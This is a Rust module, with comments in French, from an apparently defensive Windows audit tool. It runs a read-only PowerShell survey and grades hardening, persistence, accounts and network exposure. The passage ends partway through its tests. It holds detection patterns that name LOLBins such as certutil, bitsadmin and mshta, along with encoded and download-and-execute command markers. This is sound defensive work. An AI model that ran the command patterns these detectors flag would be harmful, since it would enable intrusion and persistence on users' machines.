//! Contrôles avancés Windows : durcissement, persistance, comptes et réseau. Un second script PowerShell, toujours
//! en lecture seule, répond des lignes `clé=valeur` (une clé peut se répéter, les champs d'une ligne sont séparés par `|`).
//! Une clé absente (droits, fonction non disponible) donne « Non vérifié », jamais « Conforme ».

use super::host::Host;
use super::network;
use super::{Finding, Level};

const SCRIPT: &str = r#"# multitool:deep
$ErrorActionPreference = 'SilentlyContinue'
function E($k, $v) { if ($null -ne $v -and "$v" -ne '') { "$k=$v" } }
function R($p, $n) { try { (Get-ItemProperty -Path $p -Name $n -ErrorAction Stop).$n } catch { $null } }
E 'smartscreen' (R 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer' 'SmartScreenEnabled')
E 'lsa.ppl' (R 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' 'RunAsPPL')
E 'wdigest' (R 'HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' 'UseLogonCredential')
$dg = (Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard -ClassName Win32_DeviceGuard).SecurityServicesRunning
if ($null -ne $dg) { E 'credguard' $(if ($dg -contains 1) { '1' } else { '0' }) }
foreach ($app in 'Word', 'Excel') { E "office.vba.$app" (R "HKCU:\Software\Microsoft\Office\16.0\$app\Security" 'VBAWarnings') }
E 'psv2' (Get-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root).State
E 'ps.sbl' (R 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' 'EnableScriptBlockLogging')
E 'smb.sign' (Get-SmbServerConfiguration).RequireSecuritySignature
$l = R 'HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient' 'EnableMulticast'
E 'llmnr' $(if ($null -eq $l) { 'default' } else { $l })
E 'netbios.on' @(Get-CimInstance Win32_NetworkAdapterConfiguration -Filter 'IPEnabled=true' | Where-Object { $_.TcpipNetbiosOptions -ne 2 }).Count
E 'eventlog' (Get-Service EventLog).Status
foreach ($p in 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run', 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce', 'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run', 'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce') {
  $k = Get-Item $p
  if ($k) { foreach ($n in $k.GetValueNames()) { if ($n) { "autorun=$($p.Substring(0,4))|$n|$($k.GetValue($n))" } } }
}
Get-ScheduledTask | Where-Object { $_.State -ne 'Disabled' -and $_.TaskPath -notlike '\Microsoft\*' } | Select-Object -First 60 | ForEach-Object { $a = $_.Actions | Select-Object -First 1; "task=$($_.TaskPath)$($_.TaskName)|$($a.Execute) $($a.Arguments)" }
Get-CimInstance Win32_Service | Where-Object { $_.PathName -and $_.PathName -notmatch '(?i)\\Windows\\|\\Program Files' } | Select-Object -First 60 | ForEach-Object { "service=$($_.Name)|$($_.PathName)|$($_.StartMode)|$($_.State)" }
foreach ($d in "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup", "$env:ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp") { Get-ChildItem $d -File -Force | Where-Object { $_.Name -ne 'desktop.ini' } | ForEach-Object { "startup=$($_.FullName)" } }
$ext = '*.exe', '*.dll', '*.scr', '*.bat', '*.cmd', '*.ps1', '*.vbs', '*.js', '*.hta', '*.jar'
foreach ($d in $env:TEMP, $env:APPDATA, 'C:\Users\Public') { if ($d) { Get-ChildItem -Path $d -Include $ext -Recurse -Depth 1 -File -Force | Select-Object -First 25 | ForEach-Object { "odd=$($_.FullName)|$($_.Length)" } } }
$roots = @{ Chrome = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Extensions"; Edge = "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Extensions" }
foreach ($b in $roots.Keys) { Get-ChildItem $roots[$b] -Directory | ForEach-Object { $id = $_.Name; $m = Get-ChildItem $_.FullName -Directory | Sort-Object Name -Descending | Select-Object -First 1; if ($m) { $j = Get-Content (Join-Path $m.FullName 'manifest.json') -Raw | ConvertFrom-Json; $perm = (@($j.permissions) + @($j.host_permissions)) -join ','; "ext=$b|$id|$($j.name)|$perm" } } }
$mp = Get-MpPreference
foreach ($x in @($mp.ExclusionPath) + @($mp.ExclusionProcess) + @($mp.ExclusionExtension)) { if ($x -and $x -notmatch 'N/A') { "excl=$x" } }
Get-CimInstance -Namespace root\subscription -ClassName __EventConsumer | Where-Object { $_.Name -ne 'SCM Event Log Consumer' } | ForEach-Object { "wmi=$($_.CimClass.CimClassName)|$($_.Name)" }
Get-LocalGroupMember -SID 'S-1-5-32-544' | ForEach-Object { "admin=$($_.Name)|$($_.ObjectClass)|$($_.PrincipalSource)" }
Get-LocalUser | Where-Object Enabled | ForEach-Object { if ($_.PasswordRequired -eq $false) { "nopwd=$($_.Name)" }; if ($null -eq $_.PasswordExpires -and $_.PasswordRequired) { "pwdnever=$($_.Name)" } }
Get-SmbShare | Where-Object { -not $_.Special } | ForEach-Object { $c = (Get-SmbShareAccess -Name $_.Name | Where-Object { $_.AccountName -match 'Everyone|Tout le monde|ANONYMOUS|Anonyme' -and $_.AccessRight -eq 'Full' } | Measure-Object).Count; "share=$($_.Name)|$($_.Path)|$c" }
Get-NetTCPConnection -State Listen | Where-Object { $_.LocalAddress -in '0.0.0.0', '::' } | ForEach-Object { $n = (Get-Process -Id $_.OwningProcess).ProcessName; "listen=$($_.LocalPort)|$n" } | Sort-Object -Unique
$names = (netsh wlan show profiles) | ForEach-Object { if ($_ -match '^\s+[^:]+:\s*(.+?)\s*$') { $Matches[1] } }
foreach ($n in $names | Select-Object -First 30) { $t = (netsh wlan show profile name="$n") -join ' '; "wifi=$n|$t" }
$ps = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings'
E 'proxy.on' (R $ps 'ProxyEnable')
E 'proxy.server' (R $ps 'ProxyServer')
E 'proxy.pac' (R $ps 'AutoConfigURL')
Get-DnsClientServerAddress -AddressFamily IPv4 | Where-Object { $_.ServerAddresses } | ForEach-Object { "dns=$($_.InterfaceAlias)|$($_.ServerAddresses -join ',')" }
"#;

/// Contrôles approfondis de Windows : un seul script PowerShell collecte les informations, puis `evaluate` les analyse (sans droits administrateur, ce qui est illisible est signalé comme indisponible).
pub fn checks(host: &dyn Host) -> Vec<Finding> {
    let Some(output) = host.run("powershell", &["-NoProfile", "-NonInteractive", "-Command", SCRIPT]) else {
        return vec![Finding::unknown(
            "Contrôles avancés de Windows",
            "PowerShell n'a pas répondu : durcissement, persistance, comptes et réseau n'ont pas pu être contrôlés.",
        )];
    };
    evaluate(&parse(&output))
}

type Lines = Vec<(String, String)>;

/// Découpe la sortie du script en paires `clé = valeur` (une par ligne).
fn parse(text: &str) -> Lines {
    text.lines().filter_map(|l| l.trim().split_once('=')).map(|(k, v)| (k.trim().to_string(), v.trim().to_string())).collect()
}

/// Première valeur associée à une clé, si elle existe.
fn one<'a>(v: &'a Lines, key: &str) -> Option<&'a str> {
    v.iter().find(|(k, _)| k == key).map(|(_, x)| x.as_str())
}

/// Toutes les valeurs d'une clé, chacune découpée en champs séparés par `|`.
fn all<'a>(v: &'a Lines, key: &str) -> Vec<Vec<&'a str>> {
    v.iter().filter(|(k, _)| k == key).map(|(_, x)| x.split('|').collect()).collect()
}

/// Texte en minuscules, pour comparer sans tenir compte de la casse.
fn lower(s: &str) -> String {
    s.to_lowercase()
}

/// Dossier où un programme n'a rien à faire (temporaires, public, profil itinérant).
fn odd_folder(path: &str) -> Option<&'static str> {
    let l = lower(path).replace('/', "\\");
    if l.contains("\\temp\\") || l.contains("\\tmp\\") {
        Some("dossier temporaire")
    } else if l.contains("\\users\\public\\") {
        Some("dossier public")
    } else if l.contains("\\appdata\\roaming\\") {
        Some("AppData\\Roaming")
    } else {
        None
    }
}

/// Vrai si le chemin se termine par une extension de programme ou de script (.exe, .dll, .bat, .ps1…).
fn is_script_or_program(path: &str) -> bool {
    let l = lower(path);
    [".exe", ".dll", ".scr", ".bat", ".cmd", ".ps1", ".vbs", ".js", ".hta", ".jar"].iter().any(|e| l.ends_with(e))
}

const SHELLS: &[&str] = &["powershell", "pwsh", "cmd.exe", "cmd /c", "wscript", "cscript", "mshta", "rundll32", "regsvr32", "bitsadmin", "certutil", "curl ", "wmic", "msiexec"];

/// Reconnaît une commande qui télécharge, décode ou cache son exécution, et décrit pourquoi elle est suspecte.
fn suspicious_command(cmd: &str) -> Option<String> {
    let l = lower(cmd);
    if l.contains("-enc") || l.contains("frombase64") || l.contains("downloadstring") || l.contains("-windowstyle hidden") || l.contains("-w hidden") || l.contains("iex ") || l.contains("invoke-expression") || l.contains("http://") || l.contains("https://") && SHELLS.iter().any(|s| l.contains(s)) {
        return Some("commande qui télécharge, décode ou cache son exécution".into());
    }
    if let Some(f) = odd_folder(cmd) {
        return Some(format!("programme lancé depuis {f}"));
    }
    if SHELLS.iter().any(|s| l.contains(s)) && (l.contains("\\users\\") || l.contains("%appdata%") || l.contains("%temp%")) {
        return Some("interpréteur de commandes pointant vers votre profil".into());
    }
    None
}

/// Énumère au plus `max` éléments séparés par des virgules, suivis de « … » s'il y en a d'autres.
fn list(items: &[String], max: usize) -> String {
    let mut s: Vec<&str> = items.iter().take(max).map(String::as_str).collect();
    if items.len() > max {
        s.push("…");
    }
    s.join(" ; ")
}

/// Raccourcit un texte à 90 caractères pour l'affichage.
fn cut(s: &str) -> String {
    if s.chars().count() > 90 {
        format!("{}…", s.chars().take(90).collect::<String>())
    } else {
        s.to_string()
    }
}

/// Transforme les informations collectées en constats : durcissement, persistance, comptes et exposition.
fn evaluate(v: &Lines) -> Vec<Finding> {
    let mut out = Vec::new();
    hardening(v, &mut out);
    persistence(v, &mut out);
    accounts(v, &mut out);
    exposure(v, &mut out);
    out
}

/// Constats sur le durcissement du système : SmartScreen, LSA, WDigest, Credential Guard, PowerShell 2.0 et journalisation, LLMNR, NetBIOS, signature SMB, journal des événements.
fn hardening(v: &Lines, out: &mut Vec<Finding>) {
    let on = |k: &str| one(v, k).map(|s| matches!(lower(s).as_str(), "1" | "2" | "true" | "on" | "enabled" | "warn" | "block"));
    let unknown = |t: &str| Finding::unknown(t, "Information indisponible (droits ou fonction absente).");
    // SmartScreen
    out.push(match one(v, "smartscreen").map(lower).as_deref() {
        Some("off") => Finding::new(Level::Medium, "SmartScreen", "SmartScreen est désactivé : Windows ne vous avertit plus avant d'exécuter un programme téléchargé inconnu ou réputé dangereux.", "Sécurité Windows > Contrôle des applications et du navigateur > Protection basée sur la réputation > activez SmartScreen."),
        Some(_) => Finding::ok("SmartScreen", "SmartScreen est actif."),
        None => unknown("SmartScreen"),
    });
    // LSA
    out.push(match on("lsa.ppl") {
        Some(false) => Finding::new(Level::Medium, "Protection de l'autorité de sécurité locale (LSA)", "LSA n'est pas protégé : un logiciel malveillant peut lire les mots de passe en mémoire (outils type Mimikatz).", "Sécurité Windows > Sécurité de l'appareil > Isolation du noyau > activez la « Protection de l'autorité de sécurité locale » et redémarrez."),
        Some(true) => Finding::ok("Protection de l'autorité de sécurité locale (LSA)", "Protection active."),
        None => Finding::new(Level::Medium, "Protection de l'autorité de sécurité locale (LSA)", "Le réglage RunAsPPL n'est pas défini : LSA n'est pas protégé.", "Sécurité Windows > Sécurité de l'appareil > Isolation du noyau > activez la « Protection de l'autorité de sécurité locale » et redémarrez."),
    });
    // WDigest
    if on("wdigest") == Some(true) {
        out.push(Finding::new(Level::Critical, "WDigest : mots de passe en clair en mémoire", "UseLogonCredential=1 : Windows garde votre mot de passe en clair en mémoire, ce qui le livre à tout outil de vol d'identifiants. Ce réglage est souvent posé par des attaquants.", "Regedit : HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest > UseLogonCredential = 0 (ou supprimez la valeur), puis changez vos mots de passe : ils ont pu être volés."));
    } else if one(v, "wdigest").is_some() {
        out.push(Finding::ok("WDigest", "Mots de passe non conservés en clair."));
    }
    // Credential Guard
    out.push(match on("credguard") {
        Some(true) => Finding::ok("Credential Guard", "Credential Guard est actif."),
        Some(false) => Finding::new(Level::Low, "Credential Guard", "Credential Guard n'est pas actif : les secrets d'ouverture de session ne sont pas isolés. Il n'existe que sur les éditions Entreprise et Éducation.", "Si votre édition le permet : Sécurité de l'appareil > Isolation du noyau, ou stratégie de groupe « Activer la sécurité basée sur la virtualisation »."),
        None => unknown("Credential Guard"),
    });
    // Macros Office
    for app in ["Word", "Excel"] {
        let key = format!("office.vba.{app}");
        match one(v, &key) {
            Some("1") => out.push(Finding::new(Level::High, &format!("Macros {app} : toutes autorisées"), &format!("{app} exécute toutes les macros sans avertissement : c'est la porte d'entrée des documents piégés."), &format!("{app} > Fichier > Options > Centre de gestion de la confidentialité > Paramètres des macros > « Désactiver toutes les macros avec notification » (ou sans notification)."))),
            Some(_) => out.push(Finding::ok(&format!("Macros {app}"), "Les macros demandent une autorisation ou sont bloquées.")),
            None => {}
        }
    }
    // PowerShell v2, journalisation
    out.push(match one(v, "psv2").map(lower).as_deref() {
        Some("enabled") => Finding::new(Level::Medium, "PowerShell 2.0 activé", "L'ancienne version de PowerShell permet de contourner la journalisation et les protections modernes (AMSI).", "PowerShell (administrateur) : Disable-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root"),
        Some(_) => Finding::ok("PowerShell 2.0", "Désactivé."),
        None => unknown("PowerShell 2.0"),
    });
    out.push(if one(v, "ps.sbl") == Some("1") {
        Finding::ok("Journalisation des scripts PowerShell", "Activée.")
    } else {
        Finding::new(Level::Low, "Journalisation des scripts PowerShell", "Les scripts PowerShell exécutés ne sont pas enregistrés : en cas d'attaque, il serait impossible de savoir ce qui a été lancé.", "Stratégie de groupe > Modèles d'administration > Composants Windows > Windows PowerShell > « Activer la journalisation de blocs de script PowerShell ».")
    });
    out.push(match on("smb.sign") {
        Some(false) => Finding::new(Level::Medium, "Signature SMB non exigée", "Les partages de ce poste acceptent des connexions non signées : un intrus sur le réseau peut s'interposer (attaque par relais).", "PowerShell (administrateur) : Set-SmbServerConfiguration -RequireSecuritySignature $true"),
        Some(true) => Finding::ok("Signature SMB", "Exigée."),
        None => unknown("Signature SMB"),
    });
    out.push(match one(v, "llmnr") {
        Some("0") => Finding::ok("LLMNR", "Désactivé."),
        Some(_) => Finding::new(Level::Low, "LLMNR actif", "Ce protocole de résolution de noms local peut être usurpé par un intrus du réseau pour capter des identifiants.", "Stratégie de groupe > Modèles d'administration > Réseau > Client DNS > « Désactiver la résolution de noms multidiffusion » = Activé."),
        None => unknown("LLMNR"),
    });
    out.push(match one(v, "netbios.on").and_then(|s| s.parse::<u32>().ok()) {
        Some(0) => Finding::ok("NetBIOS sur TCP/IP", "Désactivé sur toutes les cartes."),
        Some(n) => Finding::new(Level::Low, "NetBIOS sur TCP/IP actif", &format!("{n} carte(s) réseau utilisent encore NetBIOS, vieux protocole facile à usurper."), "Propriétés de la carte réseau > IPv4 > Avancé > WINS > « Désactiver NetBIOS sur TCP/IP »."),
        None => unknown("NetBIOS sur TCP/IP"),
    });
    out.push(match one(v, "eventlog").map(lower).as_deref() {
        Some("running") => Finding::ok("Journal des événements", "Le service est en cours d'exécution."),
        Some(s) => Finding::new(Level::High, "Journal des événements arrêté", &format!("Le service Journal d'événements est « {s} » : plus aucune trace des actions du système n'est conservée."), "Services (services.msc) > Journal d'événements Windows > Démarrer, type de démarrage Automatique."),
        None => unknown("Journal des événements"),
    });
}

/// Cherche les traces de persistance : programmes au démarrage, tâches planifiées, services hors dossiers système, abonnements WMI, extensions de navigateur et exclusions de l'antivirus.
fn persistence(v: &Lines, out: &mut Vec<Finding>) {
    // Démarrage automatique (clés Run, dossier Démarrage)
    let mut bad = Vec::new();
    let mut count = 0;
    for f in all(v, "autorun") {
        count += 1;
        let (name, cmd) = (f.get(1).copied().unwrap_or(""), f.get(2..).map(|r| r.join("|")).unwrap_or_default());
        if let Some(why) = suspicious_command(&cmd) {
            bad.push(format!("{name} → {} ({why})", cut(&cmd)));
        }
    }
    for f in all(v, "startup") {
        count += 1;
        if let Some(p) = f.first() {
            if suspicious_command(p).is_some() || is_script_or_program(p) && !lower(p).ends_with(".lnk") {
                bad.push(format!("dossier Démarrage : {}", cut(p)));
            }
        }
    }
    out.push(if bad.is_empty() {
        Finding::ok("Programmes lancés au démarrage", &format!("{count} entrée(s), aucune ne ressemble à une technique de logiciel malveillant."))
    } else {
        Finding::new(Level::High, "Programmes suspects lancés au démarrage", &format!("{} entrée(s) à examiner : {}.", bad.len(), list(&bad, 4)), "Vérifiez chaque entrée (Gestionnaire des tâches > Démarrage, ou Autoruns de Microsoft). Désactivez celles que vous ne connaissez pas, puis lancez un scan antivirus complet.")
    });
    // Tâches planifiées
    let tasks: Vec<String> = all(v, "task").iter().filter_map(|f| { let cmd = f.get(1).copied().unwrap_or(""); suspicious_command(cmd).map(|why| format!("{} → {} ({why})", f[0], cut(cmd.trim()))) }).collect();
    out.push(if tasks.is_empty() {
        Finding::ok("Tâches planifiées", "Aucune tâche tierce ne ressemble à une technique de logiciel malveillant.")
    } else {
        Finding::new(Level::High, "Tâches planifiées suspectes", &format!("{} tâche(s) : {}.", tasks.len(), list(&tasks, 4)), "Planificateur de tâches (taskschd.msc) : ouvrez la tâche, lisez son action, et supprimez-la si vous ne la reconnaissez pas.")
    });
    // Services hors dossiers Windows / Program Files
    let services: Vec<String> = all(v, "service").iter().filter(|f| lower(f.get(3).copied().unwrap_or("")) == "running" || lower(f.get(2).copied().unwrap_or("")) == "auto").filter_map(|f| { let path = f.get(1).copied().unwrap_or(""); let why = suspicious_command(path).or_else(|| (!path.starts_with('"') && path.contains(' ') && !lower(path).ends_with(".exe") && lower(path).contains(".exe ")).then(|| "chemin avec espaces sans guillemets".to_string())); why.map(|w| format!("{} → {} ({w})", f[0], cut(path))) }).collect();
    out.push(if services.is_empty() {
        Finding::ok("Services hors dossiers système", "Aucun service ne démarre depuis un emplacement douteux.")
    } else {
        Finding::new(Level::High, "Services dans des emplacements douteux", &format!("{} service(s) : {}.", services.len(), list(&services, 4)), "Services (services.msc) : vérifiez l'éditeur du service ; désinstallez le logiciel ou supprimez le service (sc delete <nom>, en administrateur) si vous ne le connaissez pas.")
    });
    // Exécutables dans des dossiers inhabituels
    let mut strong = Vec::new();
    let mut weak = Vec::new();
    for f in all(v, "odd") {
        let Some(path) = f.first() else { continue };
        let kind = odd_folder(path);
        let stem = path.rsplit('\\').next().unwrap_or(path);
        let double = stem.split('.').count() >= 3 && [".pdf.", ".doc.", ".docx.", ".jpg.", ".png.", ".txt.", ".xls."].iter().any(|d| lower(stem).contains(d));
        let runnable = [".exe", ".scr", ".hta", ".vbs", ".bat", ".cmd", ".ps1", ".js"].iter().any(|e| lower(stem).ends_with(e));
        if double {
            strong.push(format!("{} (double extension)", cut(path)));
        } else if matches!(kind, Some("dossier temporaire" | "dossier public")) && runnable {
            weak.push(cut(path));
        }
    }
    if !strong.is_empty() {
        out.push(Finding::new(Level::High, "Programmes dans des dossiers inhabituels", &format!("{} programme(s) déguisés ou lancés depuis un dossier temporaire : {}.", strong.len(), list(&strong, 4)), "Analysez chaque fichier avec le « Vérificateur de fichiers » de Multitool avant toute ouverture, puis supprimez ceux que vous ne reconnaissez pas."));
    } else if !weak.is_empty() {
        out.push(Finding::new(Level::Low, "Programmes dans des dossiers temporaires ou publics", &format!("{} fichier(s) exécutable(s) ou script(s) : {}. Les installateurs en laissent souvent, mais les logiciels malveillants aussi.", weak.len(), list(&weak, 4)), "Analysez-les avec le « Vérificateur de fichiers » de Multitool et supprimez ceux dont vous ne connaissez pas l'origine."));
    } else if !all(v, "odd").is_empty() || one(v, "smartscreen").is_some() {
        out.push(Finding::ok("Programmes dans les dossiers temporaires", "Rien d'inhabituel."));
    }
    // Exclusions Defender
    let excl: Vec<&str> = all(v, "excl").iter().filter_map(|f| f.first().copied()).collect();
    if !excl.is_empty() {
        let risky: Vec<String> = excl.iter().filter(|e| { let l = lower(e); odd_folder(&format!("{l}\\")).is_some() || l.contains("\\downloads") || l.contains("\\users\\") || l.len() <= 3 || matches!(l.trim_start_matches('.'), "exe" | "dll" | "ps1" | "bat" | "js" | "vbs") }).map(|s| s.to_string()).collect();
        out.push(if risky.is_empty() {
            Finding::new(Level::Low, "Exclusions de l'antivirus", &format!("{} exclusion(s) Defender : {}. Ce qui s'y trouve n'est jamais analysé.", excl.len(), excl.iter().take(4).copied().collect::<Vec<_>>().join(" ; ")), "Vérifiez que vous les avez ajoutées vous-même (Sécurité Windows > Protection contre les virus et menaces > Exclusions).")
        } else {
            Finding::new(Level::High, "Exclusions de l'antivirus dangereuses", &format!("Defender n'analyse pas : {}. Les logiciels malveillants ajoutent ce genre d'exclusion pour se cacher.", risky.join(" ; ")), "Sécurité Windows > Protection contre les virus et menaces > Gérer les paramètres > Exclusions : supprimez celles que vous ne reconnaissez pas, puis lancez un scan complet.")
        });
    }
    // WMI
    let wmi: Vec<String> = all(v, "wmi").iter().map(|f| f.join(" / ")).collect();
    if !wmi.is_empty() {
        out.push(Finding::new(Level::High, "Abonnements WMI permanents", &format!("{} abonnement(s) WMI : {}. Cette technique discrète permet à un programme de se relancer sans clé de démarrage visible.", wmi.len(), list(&wmi, 4)), "Si vous ne les avez pas créés (rare), faites analyser la machine ; supprimez-les avec Get-CimInstance -Namespace root\\subscription -ClassName __EventConsumer | Remove-CimInstance (administrateur)."));
    } else if one(v, "smartscreen").is_some() {
        out.push(Finding::ok("Abonnements WMI permanents", "Aucun."));
    }
    // Extensions de navigateur
    let mut broad = Vec::new();
    let mut total = 0;
    for f in all(v, "ext") {
        total += 1;
        let perms = lower(f.get(3).copied().unwrap_or(""));
        let wide = perms.contains("<all_urls>") || perms.contains("*://*/*") || perms.contains("http://*/*") || perms.contains("https://*/*");
        let reads = ["cookies", "webrequest", "history", "tabs", "clipboardread", "nativemessaging", "debugger", "proxy"].iter().filter(|p| perms.contains(*p)).count();
        if wide && reads >= 2 || perms.contains("nativemessaging") || perms.contains("debugger") {
            let name = f.get(2).copied().filter(|n| !n.starts_with("__MSG")).unwrap_or("(nom localisé)");
            broad.push(format!("{} [{}] {}", name, f.first().copied().unwrap_or(""), f.get(1).copied().unwrap_or("")));
        }
    }
    if !broad.is_empty() {
        out.push(Finding::new(Level::Low, "Extensions de navigateur très permissives", &format!("{} extension(s) sur {total} lisent toutes les pages ou vos cookies : {}.", broad.len(), list(&broad, 4)), "Ouvrez chrome://extensions ou edge://extensions, et supprimez celles que vous n'utilisez plus ou dont l'éditeur est inconnu."));
    } else if total > 0 {
        out.push(Finding::ok("Extensions de navigateur", &format!("{total} extension(s), aucune n'a un accès démesuré.")));
    }
}

/// Constats sur les comptes : nombre d'administrateurs locaux, comptes sans mot de passe obligatoire ou dont il n'expire jamais.
fn accounts(v: &Lines, out: &mut Vec<Finding>) {
    let admins = all(v, "admin");
    if admins.is_empty() {
        out.push(Finding::unknown("Administrateurs locaux", "Liste indisponible."));
    } else {
        let names: Vec<String> = admins.iter().map(|f| f[0].to_string()).collect();
        out.push(if admins.len() > 2 {
            Finding::new(Level::Medium, "Nombreux administrateurs locaux", &format!("{} comptes ont les droits administrateur : {}. Chacun est une porte d'entrée.", admins.len(), names.join(", ")), "Utilisez un compte standard au quotidien : Paramètres > Comptes > Autres utilisateurs > Modifier le type de compte, pour tous sauf un.")
        } else {
            Finding::ok("Administrateurs locaux", &format!("{} compte(s) : {}.", admins.len(), names.join(", ")))
        });
    }
    let nopwd: Vec<&str> = all(v, "nopwd").iter().filter_map(|f| f.first().copied()).collect();
    if !nopwd.is_empty() {
        out.push(Finding::new(Level::High, "Comptes sans mot de passe obligatoire", &format!("Compte(s) actif(s) pouvant s'ouvrir sans mot de passe : {}.", nopwd.join(", ")), "PowerShell (administrateur) : Set-LocalUser -Name <compte> -PasswordNeverExpires $false, puis définissez un mot de passe (net user <compte> *)."));
    }
    let never: Vec<&str> = all(v, "pwdnever").iter().filter_map(|f| f.first().copied()).collect();
    if !never.is_empty() {
        out.push(Finding::new(Level::Low, "Mots de passe qui n'expirent jamais", &format!("Compte(s) : {}. Un mot de passe volé reste valable indéfiniment.", never.join(", ")), "Choisissez un mot de passe long et unique, et changez-le si vous avez un doute. Sur un poste personnel, l'expiration n'est pas indispensable."));
    }
}

/// Constats sur l'exposition au réseau : dossiers partagés, partages ouverts en écriture, Wi-Fi mémorisés ouverts ou en WEP, proxy automatique.
fn exposure(v: &Lines, out: &mut Vec<Finding>) {
    let shares = all(v, "share");
    if !shares.is_empty() {
        let open: Vec<String> = shares.iter().filter(|f| f.get(2).is_some_and(|c| *c != "0")).map(|f| f[0].to_string()).collect();
        let names: Vec<String> = shares.iter().map(|f| format!("{} ({})", f[0], f.get(1).copied().unwrap_or(""))).collect();
        out.push(if open.is_empty() {
            Finding::new(Level::Low, "Dossiers partagés sur le réseau", &format!("{} partage(s) : {}.", shares.len(), list(&names, 4)), "Vérifiez qu'ils sont voulus (clic droit sur le dossier > Propriétés > Partage), et retirez ceux qui ne servent plus.")
        } else {
            Finding::new(Level::High, "Partages ouverts à tout le monde en écriture", &format!("Contrôle total accordé à « Tout le monde » sur : {}. N'importe qui du réseau peut y déposer ou effacer des fichiers.", open.join(", ")), "Propriétés du dossier > Partage avancé > Autorisations : retirez « Tout le monde » ou limitez-le à la lecture.")
        });
    } else if one(v, "smartscreen").is_some() {
        out.push(Finding::ok("Dossiers partagés sur le réseau", "Aucun partage utilisateur."));
    }
    let listen: Vec<(u16, String)> = all(v, "listen").iter().filter_map(|f| Some((f.first()?.parse().ok()?, f.get(1).copied().unwrap_or("?").to_string()))).collect();
    out.extend(network::listeners_finding(&listen));
    // Wi-Fi
    let mut wep = Vec::new();
    let mut open = Vec::new();
    for f in all(v, "wifi") {
        let text = lower(&f[1..].join("|"));
        let has_word = |w: &str| text.split(|c: char| !c.is_alphanumeric()).any(|t| t == w);
        if has_word("wep") {
            wep.push(f[0].to_string());
        } else if (has_word("open") || has_word("ouvert") || has_word("ouverte") || has_word("aperto")) && !has_word("wpa2") && !has_word("wpa3") && !has_word("wpa") {
            open.push(f[0].to_string());
        }
    }
    if !wep.is_empty() {
        out.push(Finding::new(Level::High, "Wi-Fi mémorisé en WEP", &format!("Réseau(x) utilisant le chiffrement WEP, cassable en quelques minutes : {}.", wep.join(", ")), "Passez le routeur en WPA2 ou WPA3, puis supprimez ce profil : netsh wlan delete profile name=\"<réseau>\"."));
    }
    if !open.is_empty() {
        out.push(Finding::new(Level::Medium, "Wi-Fi ouverts mémorisés", &format!("Windows se reconnecte automatiquement à des réseaux sans mot de passe : {}. Un pirate peut en créer un du même nom.", list(&open, 5)), "Supprimez ces profils : netsh wlan delete profile name=\"<réseau>\" et désactivez la connexion automatique."));
    }
    // Proxy
    let proxy_on = one(v, "proxy.on") == Some("1") && one(v, "proxy.server").is_some();
    if proxy_on || one(v, "proxy.pac").is_some() {
        let what = one(v, "proxy.server").or(one(v, "proxy.pac")).unwrap_or("");
        out.push(Finding::new(Level::Medium, "Proxy ou script de configuration automatique", &format!("Le trafic web passe par : {what}. Légitime en entreprise, mais c'est aussi un moyen d'espionner ou de rediriger la navigation."), "Si vous n'avez pas de proxy d'entreprise : Paramètres > Réseau et Internet > Proxy > désactivez « Utiliser un serveur proxy » et « Détecter automatiquement » le script."));
    } else if one(v, "smartscreen").is_some() {
        out.push(Finding::ok("Proxy", "Aucun proxy configuré."));
    }
    let dns: Vec<String> = all(v, "dns").iter().flat_map(|f| f.get(1).copied().unwrap_or("").split(',').map(|s| s.trim().to_string()).collect::<Vec<_>>()).filter(|s| !s.is_empty()).collect();
    if !dns.is_empty() {
        out.push(network::dns_finding(&dns));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(text: &str) -> Vec<Finding> {
        evaluate(&parse(text))
    }

    fn find<'a>(f: &'a [Finding], title: &str) -> &'a Finding {
        f.iter().find(|x| x.title.starts_with(title)).unwrap_or_else(|| panic!("{title} : {:?}", f.iter().map(|x| &x.title).collect::<Vec<_>>()))
    }

    #[test]
    fn hardening_gaps_are_graded() {
        let f = run("smartscreen=Off\nlsa.ppl=0\nwdigest=1\ncredguard=0\noffice.vba.Word=1\noffice.vba.Excel=2\npsv2=Enabled\nsmb.sign=False\nllmnr=default\nnetbios.on=2\neventlog=Stopped\n");
        assert_eq!(find(&f, "SmartScreen").level, Level::Medium);
        assert_eq!(find(&f, "Protection de l'autorité").level, Level::Medium);
        assert_eq!(find(&f, "WDigest").level, Level::Critical);
        assert_eq!(find(&f, "Credential Guard").level, Level::Low);
        assert_eq!(find(&f, "Macros Word").level, Level::High);
        assert_eq!(find(&f, "Macros Excel").level, Level::Ok);
        assert_eq!(find(&f, "PowerShell 2.0").level, Level::Medium);
        assert_eq!(find(&f, "Signature SMB").level, Level::Medium);
        assert_eq!(find(&f, "LLMNR").level, Level::Low);
        assert_eq!(find(&f, "NetBIOS").level, Level::Low);
        assert_eq!(find(&f, "Journal des événements").level, Level::High);
    }

    #[test]
    fn hardened_machine_is_conform_and_missing_values_are_unverified() {
        let f = run("smartscreen=Warn\nlsa.ppl=1\nwdigest=0\ncredguard=1\npsv2=Disabled\nps.sbl=1\nsmb.sign=True\nllmnr=0\nnetbios.on=0\neventlog=Running\n");
        for t in ["SmartScreen", "Protection de l'autorité", "WDigest", "Credential Guard", "PowerShell 2.0", "Journalisation", "Signature SMB", "LLMNR", "NetBIOS", "Journal des"] {
            assert_eq!(find(&f, t).level, Level::Ok, "{t}");
        }
        let empty = run("");
        assert_eq!(find(&empty, "SmartScreen").level, Level::Unknown);
